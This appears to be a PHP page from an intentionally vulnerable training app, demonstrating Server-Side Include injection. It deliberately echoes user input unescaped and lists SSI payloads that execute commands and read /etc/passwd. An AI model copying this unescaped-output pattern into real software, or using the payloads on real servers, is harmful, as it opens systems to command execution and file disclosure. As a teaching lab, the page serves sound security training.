<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SSI Injection';
include '../includes/header.php';
$name=$_GET['name']??'';
if($name) siem_log($conn,'WARN','SSI',"SSI injection test: $name",$name);
?>
<div class="container">
<div class="page-title">💾 Server-Side Include (SSI) Injection</div>
<div class="page-desc">ID: inj-05 | HIGH — SSI directives in .shtml pages execute on server</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📄 SSI Test Page</div>
  <form method="GET">
    <div class="form-group"><label>Your Name</label><input type="text" name="name" value="<?php echo htmlspecialchars($name); ?>" placeholder="<!--#exec cmd='id'-->"></div>
    <button type="submit" class="btn btn-warn">Submit</button>
  </form>
  <?php if($name): ?><div style="margin-top:10px;padding:12px;background:var(--bg3);border-radius:6px;">Hello, <?php echo $name; ?>!</div><?php endif; ?>
  <div class="alert alert-info" style="margin-top:10px;">For real SSI injection, the file must be .shtml and Apache SSI must be enabled. This page shows the concept.</div>
</div>
<div class="card">
  <div class="card-title">💡 SSI Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ SSI Directives</div>
  <code>&lt;!--#exec cmd="id"--&gt;</code><br>
  <code>&lt;!--#exec cmd="cat /etc/passwd"--&gt;</code><br>
  <code>&lt;!--#include virtual="/etc/passwd"--&gt;</code><br>
  <code>&lt;!--#echo var="DATE_LOCAL"--&gt;</code><br>
  Look for .shtml files via content discovery
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
